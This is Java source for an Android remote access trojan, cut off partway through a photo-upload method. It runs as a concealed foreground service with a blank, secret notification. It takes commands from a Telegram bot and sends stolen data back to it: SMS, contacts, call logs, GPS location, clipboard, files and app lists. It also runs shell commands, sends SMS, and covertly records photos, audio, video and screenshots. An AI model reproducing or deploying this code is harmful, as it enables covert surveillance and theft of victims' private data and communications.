package com.example.rat;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.SharedPreferences;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.content.pm.ServiceInfo;
import android.database.Cursor;
import android.hardware.Camera;
import android.location.Location;
import android.location.LocationListener;
import android.location.LocationManager;
import android.media.MediaRecorder;
import android.net.Uri;
import android.os.BatteryManager;
import android.os.Build;
import android.os.Bundle;
import android.os.IBinder;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.Settings;
import android.telephony.SmsManager;
import android.util.Base64;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.text.SimpleDateFormat;
import java.util.Arrays;
import java.util.Date;
import java.util.List;
import java.util.Locale;

public class ControlService extends Service {

    private static final String TG = "https://api.telegram.org/bot";
    private static final SimpleDateFormat DTF = new SimpleDateFormat("dd.MM HH:mm", Locale.getDefault());

    private String botToken;
    private String adminChat;
    private String deviceId;
    private long lastUpdateId = 0;
    private volatile boolean running = true;
    private volatile Location lastLocation = null;
    private boolean onlineSent = false;

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        SharedPreferences prefs = getSharedPreferences("rat", MODE_PRIVATE);
        botToken = prefs.getString("token", "").trim();
        adminChat = prefs.getString("chat", "").trim();
        lastUpdateId = prefs.getLong("offset", 0);
        if (botToken.isEmpty() || adminChat.isEmpty()) {
            stopSelf();
            return START_NOT_STICKY;
        }
        deviceId = Settings.Secure.getString(getContentResolver(),
            Settings.Secure.ANDROID_ID);
        if (deviceId == null) deviceId = "unknown_" + System.currentTimeMillis();

        NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationChannel ch = new NotificationChannel(
                "sys", "System", NotificationManager.IMPORTANCE_MIN);
            ch.setShowBadge(false);
            ch.setSound(null, null);
            ch.enableVibration(false);
            ch.setLockscreenVisibility(Notification.VISIBILITY_SECRET);
            nm.createNotificationChannel(ch);
        }
        Notification.Builder nb = Build.VERSION.SDK_INT >= 26
            ? new Notification.Builder(this, "sys")
            : new Notification.Builder(this);
        nb.setSmallIcon(android.R.drawable.stat_notify_sync)
          .setContentTitle("")
          .setContentText("")
          .setOngoing(true)
          .setPriority(Notification.PRIORITY_MIN)
          .setShowWhen(false);

        if (Build.VERSION.SDK_INT >= 29) {
            int types = ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC;
            if (Build.VERSION.SDK_INT >= 30) {
                types |= ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA;
                types |= ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE;
            }
            try {
                startForeground(1, nb.build(), types);
            } catch (Exception e) {
                try {
                    startForeground(1, nb.build(), ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
                } catch (Exception e2) {
                    startForeground(1, nb.build());
                }
            }
        } else {
            startForeground(1, nb.build());
        }

        new Thread(this::loop).start();
        return START_STICKY;
    }

    private void loop() {
        while (running) {
            try {
                if (!onlineSent) {
                    try {
                        sendOnlineWithMenu();
                        onlineSent = true;
                    } catch (Exception ignored) {}
                }
                pollAndProcess();
                Thread.sleep(1500);
            } catch (Exception e) {
                try { Thread.sleep(5000); } catch (Exception ignored) {}
            }
        }
    }

    private void sendOnlineWithMenu() throws Exception {
        String text = "✅ <b>Устройство онлайн</b>\n\n"
            + "🆔 <code>" + esc(deviceId) + "</code>\n"
            + "📱 " + esc(Build.MANUFACTURER) + " " + esc(Build.MODEL) + "\n"
            + "🤖 Android " + esc(Build.VERSION.RELEASE);

        JSONObject j = new JSONObject();
        j.put("chat_id", adminChat);
        j.put("text", text);
        j.put("parse_mode", "HTML");

        JSONArray keyboard = new JSONArray();
        keyboard.put(row(btn("📱 Устройство", "cmd:device"), btn("📍 GPS", "cmd:location")));
        keyboard.put(row(btn("📩 SMS", "cmd:sms"), btn("📇 Контакты", "cmd:contacts")));
        keyboard.put(row(btn("📞 Звонки", "cmd:calllog"), btn("📦 Приложения", "cmd:apps")));
        keyboard.put(row(btn("📷 Фото", "cmd:photo"), btn("🎥 Видео 5с", "cmd:video 5")));
        keyboard.put(row(btn("🎤 Аудио 10с", "cmd:audio 10"), btn("📸 Скриншот", "cmd:screen")));
        keyboard.put(row(btn("📋 Буфер", "cmd:clipboard"), btn("🔋 Батарея", "cmd:battery")));
        keyboard.put(row(btn("🖼 Pictures", "cmd:files pictures"), btn("📁 Download", "cmd:files download")));
        keyboard.put(row(btn("📸 Камера", "cmd:files camera"), btn("💻 Shell", "cmd:shell uname -a")));

        JSONObject markup = new JSONObject();
        markup.put("inline_keyboard", keyboard);
        j.put("reply_markup", markup);

        try {
            postJson("/sendMessage", j.toString());
        } catch (Exception e) {
            j.remove("parse_mode");
            j.remove("reply_markup");
            String plain = "online: " + deviceId + "\n" + Build.MANUFACTURER + " " + Build.MODEL
                + "\nAndroid " + Build.VERSION.RELEASE;
            j.put("text", plain);
            postJson("/sendMessage", j.toString());
        }
    }

    private JSONArray row(JSONObject a, JSONObject b) throws Exception {
        JSONArray r = new JSONArray();
        r.put(a);
        r.put(b);
        return r;
    }

    private JSONObject btn(String text, String data) throws Exception {
        JSONObject o = new JSONObject();
        o.put("text", text);
        o.put("callback_data", data);
        return o;
    }

    private void postJson(String path, String json) throws Exception {
        URL u = new URL(TG + botToken + path);
        HttpURLConnection c = (HttpURLConnection) u.openConnection();
        c.setConnectTimeout(15000);
        c.setReadTimeout(15000);
        c.setDoOutput(true);
        c.setRequestMethod("POST");
        c.setRequestProperty("Content-Type", "application/json");
        OutputStream os = c.getOutputStream();
        os.write(json.getBytes("UTF-8"));
        os.close();
        c.getInputStream().close();
    }

    private void pollAndProcess() throws Exception {
        String url = TG + botToken + "/getUpdates?timeout=25&offset=" + lastUpdateId;
        HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
        c.setConnectTimeout(15000);
        c.setReadTimeout(35000);
        BufferedReader r = new BufferedReader(new InputStreamReader(c.getInputStream()));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = r.readLine()) != null) sb.append(line);
        r.close();
        String body = sb.toString();

        JSONObject root = new JSONObject(body);
        if (!root.optBoolean("ok", false)) return;
        JSONArray updates = root.optJSONArray("result");
        if (updates == null) return;

        for (int i = 0; i < updates.length(); i++) {
            JSONObject upd = updates.getJSONObject(i);
            long uid = upd.getLong("update_id");
            if (uid >= lastUpdateId) lastUpdateId = uid + 1;

            JSONObject cbq = upd.optJSONObject("callback_query");
            if (cbq != null) {
                JSONObject from = cbq.optJSONObject("from");
                String fromId = from != null ? from.optString("id", "") : "";
                String cbId = cbq.optString("id", "");
                if (!fromId.equals(adminChat)) {
                    try { answerCallback(cbId, "not authorized"); } catch (Exception ignored) {}
                    continue;
                }
                try { answerCallback(cbId, "⏳"); } catch (Exception ignored) {}
                String data = cbq.optString("data", "");
                try { processCommandString(data); } catch (Exception ignored) {}
                continue;
            }

            JSONObject msg = upd.optJSONObject("message");
            if (msg == null) continue;
            JSONObject chat = msg.optJSONObject("chat");
            if (chat == null) continue;
            String chatId = chat.optString("id", "");
            if (!chatId.equals(adminChat)) continue;

            String text = msg.optString("text", "").trim();
            if (text.isEmpty()) continue;
            if (text.startsWith("/")) {
                if (text.equals("/menu") || text.equals("/start")) {
                    try { sendOnlineWithMenu(); } catch (Exception ignored) {}
                }
                continue;
            }
            try { processCommandString(text); } catch (Exception ignored) {}
        }
        SharedPreferences.Editor e = getSharedPreferences("rat", MODE_PRIVATE).edit();
        e.putLong("offset", lastUpdateId);
        e.apply();
    }

    private void processCommandString(String input) throws Exception {
        String text = input.trim();
        if (text.startsWith("cmd:")) text = text.substring(4);
        if (text.startsWith("#")) {
            int space = text.indexOf(' ');
            if (space == -1) return;
            String id = text.substring(1, space);
            if (!id.equals(deviceId)) return;
            text = text.substring(space + 1).trim();
        }
        if (text.isEmpty()) return;

        String[] parts = text.split("\\s+", 2);
        String cmd = parts[0];
        String arg = parts.length > 1 ? parts[1] : "";

        String result = exec(cmd, arg);
        if (result.equals("photo_sent") || result.equals("audio_sent")
                || result.equals("video_sent") || result.equals("file_sent")) return;
        try {
            sendMessage(result);
        } catch (Exception ignored) {}
    }

    private void answerCallback(String cbId, String text) throws Exception {
        JSONObject j = new JSONObject();
        j.put("callback_query_id", cbId);
        j.put("text", text);
        postJson("/answerCallbackQuery", j.toString());
    }

    private void sendMessage(String text) throws Exception {
        String toSend = text;
        if (toSend.length() > 4090) {
            int cut = toSend.lastIndexOf('\n', 4080);
            if (cut < 500) cut = 4080;
            toSend = toSend.substring(0, cut) + "\n…";
        }
        JSONObject j = new JSONObject();
        j.put("chat_id", adminChat);
        j.put("text", toSend);
        j.put("parse_mode", "HTML");
        try {
            postJson("/sendMessage", j.toString());
        } catch (Exception e) {
            String plain = toSend.replaceAll("<[^>]+>", "")
                .replace("&lt;", "<")
                .replace("&gt;", ">")
                .replace("&amp;", "&");
            if (plain.length() > 4090) plain = plain.substring(0, 4080);
            j.put("text", plain);
            j.remove("parse_mode");
            postJson("/sendMessage", j.toString());
        }
    }

    private String exec(String cmd, String arg) {
        try {
            switch (cmd) {
                case "ping":      return "✅ <b>pong</b>\n🕒 " + DTF.format(new Date());
                case "device":    return getDeviceInfo();
                case "location":  return getLocation();
                case "contacts":  return getContacts();
                case "sms":       return getSms();
                case "calllog":   return getCallLog();
                case "files":     return listFiles(arg.isEmpty() ? "/sdcard" : arg);
                case "download":  return downloadFile(arg);
                case "view":      return viewFile(arg);
                case "shell":     return shell(arg);
                case "apps":      return getInstalledApps();
                case "sms_send":  return sendSms(arg);
                case "photo":     return takePhotoAndSend();
                case "audio":     return recordAndSend(arg);
                case "video":     return recordVideoAndSend(arg);
                case "screen":    return takeScreenAndSend();
                case "battery":   return getBattery();
                case "clipboard": return getClipboard();
                default: return "❓ Неизвестная команда: <code>" + esc(cmd) + "</code>";
            }
        } catch (Exception e) {
            return "❌ Ошибка: " + esc(e.getMessage());
        }
    }

    private String esc(String s) {
        if (s == null) return "";
        return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;");
    }

    private String mapShortcut(String s) {
        switch (s) {
            case "pictures":    return "/sdcard/Pictures";
            case "dcim":        return "/sdcard/DCIM";
            case "camera":      return "/sdcard/DCIM/Camera";
            case "screenshots": return "/sdcard/DCIM/Screenshots";
            case "download":    return "/sdcard/Download";
            case "downloads":   return "/sdcard/Download";
            case "docs":        return "/sdcard/Documents";
            case "documents":   return "/sdcard/Documents";
            case "music":       return "/sdcard/Music";
            case "videos":      return "/sdcard/Movies";
            case "movies":      return "/sdcard/Movies";
            case "whatsapp":    return "/sdcard/Android/media/com.whatsapp/WhatsApp/Media";
            case "telegram":    return "/sdcard/Telegram";
            case "android":     return "/sdcard/Android";
            case "sdcard":      return "/sdcard";
            case "root":        return "/sdcard";
            default:            return null;
        }
    }

    private String resolvePath(String arg) {
        if (arg == null) return "/sdcard";
        String trimmed = arg.trim();
        if (trimmed.isEmpty()) return "/sdcard";

        int slash = trimmed.indexOf('/');
        if (slash > 0) {
            String head = trimmed.substring(0, slash);
            String tail = trimmed.substring(slash);
            String mapped = mapShortcut(head.toLowerCase());
            if (mapped != null) return mapped + tail;
        }

        String mapped = mapShortcut(trimmed.toLowerCase());
        if (mapped != null) return mapped;

        if (trimmed.startsWith("/")) return trimmed;

        return "/sdcard/" + trimmed;
    }

    private String getDeviceInfo() {
        StringBuilder sb = new StringBuilder();
        sb.append("📱 <b>Устройство</b>\n\n");
        sb.append("🆔 ID: <code>").append(esc(deviceId)).append("</code>\n");
        sb.append("📱 Модель: ").append(esc(Build.MODEL)).append("\n");
        sb.append("🏭 Производитель: ").append(esc(Build.MANUFACTURER)).append("\n");
        sb.append("🏷 Бренд: ").append(esc(Build.BRAND)).append("\n");
        sb.append("🤖 Android: ").append(esc(Build.VERSION.RELEASE)).append("\n");
        sb.append("🔧 SDK: ").append(Build.VERSION.SDK_INT).append("\n");
        try { sb.append("🔢 Серийник: <code>").append(esc(Build.getSerial())).append("</code>\n"); }
        catch (Exception ignored) {}
        return sb.toString();
    }

    private String getBattery() {
        try {
            IntentFilter iFilter = new IntentFilter(Intent.ACTION_BATTERY_CHANGED);
            Intent batteryStatus = registerReceiver(null, iFilter);
            if (batteryStatus == null) return "❌ Нет данных о батарее";

            int level = batteryStatus.getIntExtra(BatteryManager.EXTRA_LEVEL, -1);
            int scale = batteryStatus.getIntExtra(BatteryManager.EXTRA_SCALE, -1);
            int percent = scale > 0 ? (int) (level * 100 / (float) scale) : -1;

            int status = batteryStatus.getIntExtra(BatteryManager.EXTRA_STATUS, -1);
            boolean charging = status == BatteryManager.BATTERY_STATUS_CHARGING;
            boolean full = status == BatteryManager.BATTERY_STATUS_FULL;

            int plugged = batteryStatus.getIntExtra(BatteryManager.EXTRA_PLUGGED, -1);
            String plugStr;
            switch (plugged) {
                case BatteryManager.BATTERY_PLUGGED_AC: plugStr = "🔌 Зарядка (AC)"; break;
                case BatteryManager.BATTERY_PLUGGED_USB: plugStr = "💻 USB"; break;
                case BatteryManager.BATTERY_PLUGGED_WIRELESS: plugStr = "📡 Беспроводная"; break;
                default: plugStr = "🔋 От батареи";
            }

            int temp = batteryStatus.getIntExtra(BatteryManager.EXTRA_TEMPERATURE, 0);
            double tempC = temp / 10.0;

            int voltage = batteryStatus.getIntExtra(BatteryManager.EXTRA_VOLTAGE, 0);
            String tech = batteryStatus.getStringExtra(BatteryManager.EXTRA_TECHNOLOGY);
            int health = batteryStatus.getIntExtra(BatteryManager.EXTRA_HEALTH, -1);

            String healthStr;
            switch (health) {
                case BatteryManager.BATTERY_HEALTH_GOOD: healthStr = "✅ Хорошее"; break;
                case BatteryManager.BATTERY_HEALTH_OVERHEAT: healthStr = "🔥 Перегрев"; break;
                case BatteryManager.BATTERY_HEALTH_DEAD: healthStr = "☠️ Мёртвая"; break;
                case BatteryManager.BATTERY_HEALTH_OVER_VOLTAGE: healthStr = "⚡ Перевольтаж"; break;
                case BatteryManager.BATTERY_HEALTH_UNSPECIFIED_FAILURE: healthStr = "⚠️ Сбой"; break;
                case BatteryManager.BATTERY_HEALTH_COLD: healthStr = "❄️ Холодная"; break;
                default: healthStr = "❔ Неизвестно";
            }

            String emoji = percent > 50 ? "🟢" : (percent > 20 ? "🟡" : "🔴");

            StringBuilder sb = new StringBuilder();
            sb.append("🔋 <b>Батарея</b>\n\n");
            sb.append(emoji).append(" <b>").append(percent).append("%</b>\n");
            sb.append(plugStr).append("\n");
            if (full) sb.append("✅ Полностью заряжена\n");
            else if (charging) sb.append("⚡ Заряжается\n");
            sb.append("🌡 Температура: ").append(String.format(Locale.US, "%.1f°C", tempC)).append("\n");
            sb.append("⚡ Напряжение: ").append(voltage).append(" mV\n");
            if (tech != null) sb.append("🔬 Тип: ").append(esc(tech)).append("\n");
            sb.append("💊 Здоровье: ").append(healthStr).append("\n");
            return sb.toString();
        } catch (Exception e) {
            return "❌ Ошибка батареи: " + esc(e.getMessage());
        }
    }

    private String getLocation() {
        try {
            LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
            Location l = null;
            try { l = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER); } catch (Exception ignored) {}
            if (l == null) try { l = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER); } catch (Exception ignored) {}
            if (l == null) {
                for (String prov : new String[]{LocationManager.GPS_PROVIDER, LocationManager.NETWORK_PROVIDER}) {
                    try {
                        lm.requestSingleUpdate(prov, new LocationListener() {
                            public void onLocationChanged(Location location) { lastLocation = location; }
                            public void onStatusChanged(String p, int s, Bundle b) {}
                            public void onProviderEnabled(String p) {}
                            public void onProviderDisabled(String p) {}
                        }, null);
                    } catch (Exception ignored) {}
                }
                Thread.sleep(3000);
                l = lastLocation;
            }
            if (l == null) return "📍 <b>GPS</b>\n\n⚠️ Координаты ещё не получены.\nОтправь команду ещё раз через 15 сек.";
            double lat = l.getLatitude(), lon = l.getLongitude();
            return "📍 <b>Геолокация</b>\n\n"
                + "🌐 Широта: <code>" + String.format(Locale.US, "%.6f", lat) + "</code>\n"
                + "🌐 Долгота: <code>" + String.format(Locale.US, "%.6f", lon) + "</code>\n"
                + "🎯 Точность: ±" + Math.round(l.getAccuracy()) + " м\n"
                + "🗺 <a href=\"https://maps.google.com/?q=" + lat + "," + lon + "\">Открыть на карте</a>";
        } catch (Exception e) {
            return "❌ Ошибка геолокации: " + esc(e.getMessage());
        }
    }

    private String getContacts() {
        StringBuilder sb = new StringBuilder();
        sb.append("📇 <b>Контакты</b>\n\n");
        int count = 0;
        Cursor c = getContentResolver().query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null);
        if (c != null) {
            while (c.moveToNext() && count < 30) {
                String n = c.getString(c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME));
                String p = c.getString(c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER));
                if (n == null) n = "—";
                if (p == null) p = "—";
                sb.append("👤 <b>").append(esc(n)).append("</b>\n");
                sb.append("📞 <code>").append(esc(p)).append("</code>\n\n");
                count++;
            }
            c.close();
        }
        if (count == 0) return "📇 <b>Контакты</b>\n\n📭 Пусто (или нет разрешения)";
        sb.append("… показано ").append(count).append(" контактов");
        return sb.toString();
    }

    private String getSms() {
        StringBuilder sb = new StringBuilder();
        sb.append("📩 <b>SMS (последние 20)</b>\n\n");
        int count = 0;
        Cursor c = getContentResolver().query(
            Uri.parse("content://sms/inbox"), null, null, null, "date DESC");
        if (c != null) {
            while (c.moveToNext() && count < 20) {
                String a = c.getString(c.getColumnIndexOrThrow("address"));
                String b = c.getString(c.getColumnIndexOrThrow("body"));
                long d = c.getLong(c.getColumnIndexOrThrow("date"));
                if (b == null) b = "";
                if (b.length() > 180) b = b.substring(0, 180) + "…";
                sb.append("👤 <b>").append(esc(a)).append("</b>\n");
                sb.append("🕒 ").append(DTF.format(new Date(d))).append("\n");
                sb.append("💬 ").append(esc(b)).append("\n\n");
                count++;
            }
            c.close();
        }
        if (count == 0) return "📩 <b>SMS</b>\n\n📭 Пусто (или нет разрешения)";
        return sb.toString();
    }

    private String getCallLog() {
        StringBuilder sb = new StringBuilder();
        sb.append("📞 <b>Журнал звонков (последние 20)</b>\n\n");
        int count = 0;
        Cursor c = getContentResolver().query(
            CallLog.Calls.CONTENT_URI, null, null, null, "date DESC");
        if (c != null) {
            while (c.moveToNext() && count < 20) {
                String n = c.getString(c.getColumnIndex(CallLog.Calls.NUMBER));
                int t = c.getInt(c.getColumnIndex(CallLog.Calls.TYPE));
                long d = c.getLong(c.getColumnIndex(CallLog.Calls.DATE));
                long dur = c.getLong(c.getColumnIndex(CallLog.Calls.DURATION));
                String arrow;
                switch (t) {
                    case CallLog.Calls.INCOMING_TYPE: arrow = "📥 Входящий"; break;
                    case CallLog.Calls.OUTGOING_TYPE: arrow = "📤 Исходящий"; break;
                    case CallLog.Calls.MISSED_TYPE:   arrow = "❌ Пропущенный"; break;
                    case CallLog.Calls.REJECTED_TYPE: arrow = "🚫 Отклонённый"; break;
                    default: arrow = "❔ Другое";
                }
                sb.append(arrow).append("\n");
                sb.append("👤 <code>").append(esc(n == null ? "—" : n)).append("</code>\n");
                sb.append("🕒 ").append(DTF.format(new Date(d))).append("\n");
                if (dur > 0) sb.append("⏱ ").append(fmtDuration(dur)).append("\n");
                sb.append("\n");
                count++;
            }
            c.close();
        }
        if (count == 0) return "📞 <b>Звонки</b>\n\n📭 Пусто (или нет разрешения)";
        return sb.toString();
    }

    private String fmtDuration(long secs) {
        if (secs < 60) return secs + " сек";
        long m = secs / 60, s = secs % 60;
        if (m < 60) return m + " мин " + s + " сек";
        long h = m / 60; m = m % 60;
        return h + " ч " + m + " мин";
    }

    private String listFiles(String path) {
        String resolved = resolvePath(path);
        File f = new File(resolved);
        if (!f.exists()) return "📁 <b>" + esc(resolved) + "</b>\n\n❌ Не найдено";
        StringBuilder sb = new StringBuilder();
        sb.append("📁 <b>").append(esc(resolved)).append("</b>\n\n");
        File[] files = f.listFiles();
        if (files == null || files.length == 0) return sb + "📭 Пусто";
        Arrays.sort(files, (a, b) -> a.getName().compareToIgnoreCase(b.getName()));
        int limit = 0;
        for (File x : files) {
            if (limit++ >= 60) { sb.append("… и ещё ").append(files.length - 60).append("\n"); break; }
            if (x.isDirectory()) {
                File[] inner = x.listFiles();
                int cnt = inner == null ? 0 : inner.length;
                sb.append("📁 <b>").append(esc(x.getName())).append("/</b>  ·  ").append(cnt).append(" эл.\n");
            } else {
                sb.append("📄 ").append(esc(x.getName())).append("  ·  ").append(fmtSize(x.length())).append("\n");
            }
        }
        sb.append("\n💡 <i>Скачать:</i> <code>view ").append(esc(resolved)).append("/файл</code>\n");
        sb.append("💡 <i>В папку:</i> <code>files ").append(esc(resolved)).append("/имя</code>");
        return sb.toString();
    }

    private String fmtSize(long b) {
        if (b < 1024) return b + " B";
        if (b < 1024 * 1024) return String.format(Locale.US, "%.1f KB", b / 1024.0);
        if (b < 1024L * 1024 * 1024) return String.format(Locale.US, "%.1f MB", b / 1048576.0);
        return String.format(Locale.US, "%.2f GB", b / 1073741824.0);
    }

    private String downloadFile(String path) throws Exception {
        String resolved = resolvePath(path);
        File f = new File(resolved);
        if (!f.exists() || f.isDirectory()) return "❌ Не файл: " + esc(resolved);
        long size = f.length();
        if (size > 40L * 1024 * 1024) return "⚠️ Слишком большой: " + fmtSize(size) + " (лимит 40 MB)";
        sendDocument(f);
        return "file_sent";
    }

    private String viewFile(String path) throws Exception {
        String resolved = resolvePath(path);
        File f = new File(resolved);
        if (!f.exists() || f.isDirectory()) return "❌ Не файл: " + esc(resolved);
        long size = f.length();
        if (size > 40L * 1024 * 1024) return "⚠️ Слишком большой: " + fmtSize(size);

        String low = resolved.toLowerCase();
        if (low.endsWith(".jpg") || low.endsWith(".jpeg") || low.endsWith(".png")
                || low.endsWith(".webp")) {
            sendPhoto(f);
            return "photo_sent";
        }
        sendDocument(f);
        return "file_sent";
    }

    private String shell(String cmd) throws Exception {
        Process p = Runtime.getRuntime().exec(new String[]{"sh", "-c", cmd});
        BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
        BufferedReader er = new BufferedReader(new InputStreamReader(p.getErrorStream()));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = r.readLine()) != null) sb.append(line).append("\n");
        while ((line = er.readLine()) != null) sb.append(line).append("\n");
        p.waitFor();
        String out = sb.toString();
        if (out.length() > 3200) out = out.substring(0, 3200) + "\n…";
        if (out.isEmpty()) out = "(нет вывода)";
        return "💻 <b>shell:</b> <code>" + esc(cmd) + "</code>\n\n<pre>" + esc(out) + "</pre>";
    }

    private String getInstalledApps() {
        StringBuilder sb = new StringBuilder();
        sb.append("📦 <b>Приложения</b>\n\n");
        PackageManager pm = getPackageManager();
        List<ApplicationInfo> apps = pm.getInstalledApplications(PackageManager.GET_META_DATA);
        int count = 0;
        for (ApplicationInfo a : apps) {
            if (count++ >= 60) { sb.append("… и ещё ").append(apps.size() - 60).append("\n"); break; }
            String label = String.valueOf(pm.getApplicationLabel(a));
            sb.append("• ").append(esc(label)).append("\n  <code>").append(esc(a.packageName)).append("</code>\n");
        }
        return sb.toString();
    }

    private String sendSms(String arg) {
        try {
            JSONObject j = new JSONObject(arg);
            String to = j.getString("to");
            String body = j.getString("body");
            SmsManager sm = SmsManager.getDefault();
            sm.sendTextMessage(to, null, body, null, null);
            return "✅ SMS отправлено\n👤 " + esc(to) + "\n💬 " + esc(body);
        } catch (Exception e) {
            return "❌ Ошибка SMS: " + esc(e.getMessage()) + "\n\nФормат:\n<code>sms_send {\"to\":\"+7...\",\"body\":\"текст\"}</code>";
        }
    }

    @SuppressWarnings("deprecation")
    private String takePhotoAndSend() {
        Camera cam = null;
        try {
            cam = Camera.open(0);
            if (cam == null) return "❌ Камера недоступна";
            final File out = new File(getExternalFilesDir(null),
                "shot_" + System.currentTimeMillis() + ".jpg");
            cam.takePicture(null, null, new Camera.PictureCallback() {
                public void onPictureTaken(byte[] data, Camera camera) {
                    try {
                        FileOutputStream fos = new FileOutputStream(out);
                        fos.write(data);
                        fos.close();
                    } catch (Exception ignored) {}
                    camera.release();
                }
            });
            Thread.sleep(3000);
            if (!out.exists()) return "⚠️ Фото не сделано — попробуй ещё раз";
            sendPhoto(out);
            return "photo_sent";
        } catch (Exception e) {
            if (cam != null) try { cam.release(); } catch (Exception ignored) {}
            return "❌ Ошибка камеры: " + esc(e.getMessage());
        }
    }

    private String recordAndSend(String arg) {
        int seconds = 10;
        try { if (arg != null && !arg.trim().isEmpty()) seconds = Integer.parseInt(arg.trim()); }
        catch (Exception ignored) {}
        if (seconds < 2) seconds = 2;
        if (seconds > 60) seconds = 60;

        try { sendMessage("🎤 Запись " + seconds + " сек..."); } catch (Exception ignored) {}

        MediaRecorder mr = null;
        try {
            File out = new File(getExternalFilesDir(null),
                "voice_" + System.currentTimeMillis() + ".m4a");
            mr = new MediaRecorder();
            mr.setAudioSource(MediaRecorder.AudioSource.MIC);
            mr.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
            mr.setAudioEncoder(MediaRecorder.AudioEncoder.AAC);
            mr.setAudioEncodingBitRate(96000);
            mr.setAudioSamplingRate(44100);
            mr.setOutputFile(out.getAbsolutePath());
            mr.prepare();
            mr.start();
            Thread.sleep(seconds * 1000L);
            try { mr.stop(); } catch (Exception ignored) {}
            mr.reset();
            mr.release();
            mr = null;

            if (!out.exists() || out.length() < 500) {
                return "⚠️ Запись пустая — микрофон недоступен или занят другим приложением";
            }
            sendAudio(out, seconds);
            return "audio_sent";
        } catch (Exception e) {
            if (mr != null) try { mr.release(); } catch (Exception ignored) {}
            return "❌ Ошибка записи: " + esc(e.getMessage());
        }
    }

    @SuppressWarnings("deprecation")
    private String recordVideoAndSend(String arg) {
        int seconds = 5;
        try { if (arg != null && !arg.trim().isEmpty()) seconds = Integer.parseInt(arg.trim()); }
        catch (Exception ignored) {}
        if (seconds < 2) seconds = 2;
        if (seconds > 30) seconds = 30;

        try { sendMessage("🎥 Запись видео " + seconds + " сек..."); } catch (Exception ignored) {}

        MediaRecorder mr = null;
        Camera cam = null;
        try {
            File out = new File(getExternalFilesDir(null),
                "video_" + System.currentTimeMillis() + ".mp4");
            cam = Camera.open(0);
            if (cam == null) return "❌ Камера недоступна";

            Camera.CameraInfo info = new Camera.CameraInfo();
            Camera.getCameraInfo(0, info);

            cam.unlock();
            mr = new MediaRecorder();
            mr.setCamera(cam);
            mr.setAudioSource(MediaRecorder.AudioSource.MIC);
            mr.setVideoSource(MediaRecorder.VideoSource.CAMERA);
            mr.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
            mr.setAudioEncoder(MediaRecorder.AudioEncoder.AAC);
            mr.setVideoEncoder(MediaRecorder.VideoEncoder.H264);
            mr.setVideoSize(640, 480);
            mr.setVideoFrameRate(20);
            mr.setVideoEncodingBitRate(600000);
            mr.setAudioEncodingBitRate(96000);
            mr.setAudioSamplingRate(44100);
            mr.setOutputFile(out.getAbsolutePath());
            mr.setOrientationHint(info.orientation);

            mr.prepare();
            mr.start();
            Thread.sleep(seconds * 1000L);
            try { mr.stop(); } catch (Exception ignored) {}
            try { mr.reset(); } catch (Exception ignored) {}
            try { mr.release(); } catch (Exception ignored) {}
            mr = null;
            try { cam.lock(); } catch (Exception ignored) {}
            try { cam.release(); } catch (Exception ignored) {}
            cam = null;

            if (!out.exists() || out.length() < 1000) {
                return "⚠️ Видео не записалось — камера занята?";
            }
            sendVideo(out, seconds);
            return "video_sent";
        } catch (Exception e) {
            if (mr != null) try { mr.release(); } catch (Exception ignored) {}
            if (cam != null) try { cam.release(); } catch (Exception ignored) {}
            return "❌ Ошибка видео: " + esc(e.getMessage());
        }
    }

    private String takeScreenAndSend() {
        if (Build.VERSION.SDK_INT < 30) {
            return "⚠️ Скриншот требует Android 11+\nТвой: Android " + Build.VERSION.RELEASE;
        }
        ClipboardAccessibilityService acc = ClipboardAccessibilityService.getInstance();
        if (acc == null) {
            return "⚠️ Accessibility Service не активен\n"
                + "Настройки → Доступность → System Accessibility → Вкл";
        }

        try { sendMessage("📸 Делаю скриншот..."); } catch (Exception ignored) {}

        final Object lock = new Object();
        final boolean[] completed = {false};
        final File[] result = {null};

        acc.takeScreen(new ClipboardAccessibilityService.ScreenCallback() {
            @Override
            public void onDone(File file) {
                synchronized (lock) {
                    result[0] = file;
                    completed[0] = true;
                    lock.notifyAll();
                }
            }
        });

        synchronized (lock) {
            long deadline = System.currentTimeMillis() + 8000;
            while (!completed[0]) {
                long wait = deadline - System.currentTimeMillis();
                if (wait <= 0) break;
                try { lock.wait(wait); } catch (InterruptedException e) { break; }
            }
        }

        if (result[0] == null || !result[0].exists()) {
            return "❌ Скриншот не удался\n\nПричины:\n• Android < 11 (не поддерживает)\n• Accessibility Service отключён\n• Samsung запретил скриншот из фона";
        }
        try {
            sendPhoto(result[0]);
            return "photo_sent";
        } catch (Exception e) {
            return "❌ Ошибка отправки: " + esc(e.getMessage());
        }
    }

    private void sendPhoto(File photo) throws Exception {
        String boundary = "----TgBoundary" + System.currentTimeMillis();
        URL u = new URL(TG + botToken + "/sendPhoto");
        HttpURLConnection c = (HttpURLConnection) u.openConnection();
        c.setConnectTimeout(30000);
        c.setReadTimeout(30000);
        c.setDoOutput(true);
